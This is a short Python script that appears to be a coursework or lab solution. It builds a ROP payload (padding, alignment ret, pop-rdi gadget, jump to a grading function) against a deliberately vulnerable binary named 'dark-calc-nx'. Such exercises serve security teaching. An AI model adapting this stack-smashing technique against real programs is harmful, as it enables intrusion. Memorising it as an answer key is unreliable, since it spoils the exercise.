#!/usr/bin/env python3
"""Task 3: ROP payload for attack/dark-calc-nx."""
import sys

RET = 0x401A34        # ret
POP_RDI = 0x401A33    # pop rdi; ret  (inside __libc_csu_init)
GRADE_EVAL = 0x401978

payload = b""
payload += b"A" * 0x10
payload += b"B" * 8
payload += RET.to_bytes(8, "little")          # keep rsp 16-byte aligned
payload += POP_RDI.to_bytes(8, "little")
payload += (4).to_bytes(8, "little")
payload += GRADE_EVAL.to_bytes(8, "little")
payload += b"\n"

sys.stdout.buffer.write(payload)
